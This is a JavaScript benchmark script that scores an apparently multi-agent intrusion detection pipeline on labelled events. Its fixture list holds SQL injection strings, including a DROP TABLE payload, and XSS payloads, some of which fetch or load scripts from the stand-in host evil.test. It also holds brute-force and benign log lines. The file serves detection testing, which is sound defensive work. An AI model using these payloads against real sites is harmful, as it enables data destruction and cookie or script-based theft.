const fs = require("fs");
const path = require("path");
const { performance } = require("perf_hooks");

const { ingestLogs } = require("../agents/ingestionAgent");
const { analyzeLogs } = require("../agents/analysisAgent");
const { computeDeterministicSeverity } = require("../agents/decisionAgent");
const { shouldBlockAttack } = require("../agents/responseAgent");

const LABELED_EVENTS = [
  // SQL Injection (6)
  { source_ip: "10.0.0.10", payload: "' OR 1=1 --", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  { source_ip: "10.0.0.11", payload: "UNION SELECT username, password FROM users", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  { source_ip: "10.0.0.12", payload: "admin'; DROP TABLE sessions; --", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  { source_ip: "10.0.0.13", payload: "%27 AND 1=1", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  { source_ip: "10.0.0.14", payload: "id=1' OR 'a'='a", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  { source_ip: "10.0.0.15", payload: "UNION ALL SELECT null, version()", expected_type: "SQL Injection", expected_severity: "Critical", expected_block: true },
  // XSS (6)
  { source_ip: "10.0.1.10", payload: "<script>alert(1)</script>", expected_type: "XSS", expected_severity: "High", expected_block: true },
  { source_ip: "10.0.1.11", payload: "<img src=x onerror=alert(document.cookie)>", expected_type: "XSS", expected_severity: "High", expected_block: true },
  { source_ip: "10.0.1.12", payload: "javascript:fetch('https://evil.test')", expected_type: "XSS", expected_severity: "High", expected_block: true },
  { source_ip: "10.0.1.13", payload: "<svg onload=alert(1)>", expected_type: "XSS", expected_severity: "High", expected_block: true },
  { source_ip: "10.0.1.14", payload: "<SCRIPT src='http://evil.test/x.js'>", expected_type: "XSS", expected_severity: "High", expected_block: true },
  { source_ip: "10.0.1.15", payload: "<body onmouseover=alert(1)>", expected_type: "XSS", expected_severity: "High", expected_block: true },
  // Brute Force (2 single-IP bursts: 5 attempts = Medium+Block, 10 attempts = Critical+Block)
  { source_ip: "10.0.2.10", payload: "login failed for admin", repeat: 5, expected_type: "Brute Force", expected_severity: "Medium", expected_block: true },
  { source_ip: "10.0.2.11", payload: "invalid password for root", repeat: 10, expected_type: "Brute Force", expected_severity: "Critical", expected_block: true },
  // Benign Traffic (6)
  { source_ip: "10.0.3.10", payload: "GET /api/health 200 OK", expected_type: "Benign", expected_severity: "Low", expected_block: false },
  { source_ip: "10.0.3.11", payload: "POST /login success user=alice", expected_type: "Benign", expected_severity: "Low", expected_block: false },
  { source_ip: "10.0.3.12", payload: "GET /dashboard?tab=overview", expected_type: "Benign", expected_severity: "Low", expected_block: false },
  { source_ip: "10.0.3.13", payload: "Search query: select best hotel in guntur", expected_type: "Benign", expected_severity: "Low", expected_block: false },
  { source_ip: "10.0.3.14", payload: "User updated profile bio safely", expected_type: "Benign", expected_severity: "Low", expected_block: false },
  { source_ip: "10.0.3.15", payload: "GET /static/app.js 304 Not Modified", expected_type: "Benign", expected_severity: "Low", expected_block: false }
];

function evaluateBenchmark() {
  let tp = 0, fp = 0, tn = 0, fn = 0;
  let sevCorrect = 0;
  let blockCorrect = 0;
  const latenciesMs = [];

  for (const tc of LABELED_EVENTS) {
    const count = tc.repeat || 1;
    const batch = Array.from({ length: count }, () => ({
      source_ip: tc.source_ip,
      payload: tc.payload
    }));

    const t0 = performance.now();
    const attacks = analyzeLogs(batch);
    const sev = computeDeterministicSeverity(attacks);
    const block = attacks.some(a => shouldBlockAttack(a));
    latenciesMs.push(performance.now() - t0);

    const detectedTypes = attacks[0]?.types || [];
    const isAttack = tc.expected_type !== "Benign";
    const predAttack = detectedTypes.length > 0;

    if (isAttack && predAttack && detectedTypes.includes(tc.expected_type)) tp++;
    else if (!isAttack && !predAttack) tn++;
    else if (!isAttack && predAttack) fp++;
    else fn++;

    if (sev === tc.expected_severity) sevCorrect++;
    if (block === tc.expected_block) blockCorrect++;
  }

  latenciesMs.sort((a, b) => a - b);
  const p50 = latenciesMs[Math.floor(latenciesMs.length * 0.5)];
  const p95 = latenciesMs[Math.floor(latenciesMs.length * 0.95)];

  const precision = tp / (tp + fp || 1);
  const recall = tp / (tp + fn || 1);
  const f1 = (2 * precision * recall) / (precision + recall || 1);

  const logs = ingestLogs();
  const incidents = JSON.parse(fs.readFileSync(path.join(__dirname, "../data/incidents.json"), "utf-8"));
  const blocked = JSON.parse(fs.readFileSync(path.join(__dirname, "../data/blocked_ips.json"), "utf-8"));

  const report = {
    benchmark_cases: LABELED_EVENTS.length,
    detection_accuracy: Number(((tp + tn) / LABELED_EVENTS.length).toFixed(4)),
    precision: Number(precision.toFixed(4)),
    recall: Number(recall.toFixed(4)),
    f1: Number(f1.toFixed(4)),
    false_positive_rate: Number((fp / (fp + tn || 1)).toFixed(4)),
    severity_accuracy: Number((sevCorrect / LABELED_EVENTS.length).toFixed(4)),
    auto_block_accuracy: Number((blockCorrect / LABELED_EVENTS.length).toFixed(4)),
    pipeline_latency_p50_ms: Number(p50.toFixed(3)),
    pipeline_latency_p95_ms: Number(p95.toFixed(3)),
    repo_dataset: {
      stored_logs: logs.length,
      recorded_incidents: incidents.length,
      blocked_ips: blocked.length
    }
  };

  console.log(JSON.stringify(report, null, 2));
  if (report.detection_accuracy < 1.0 || report.severity_accuracy < 1.0 || report.auto_block_accuracy < 1.0) {
    process.exitCode = 1;
  }
}

evaluateBenchmark();
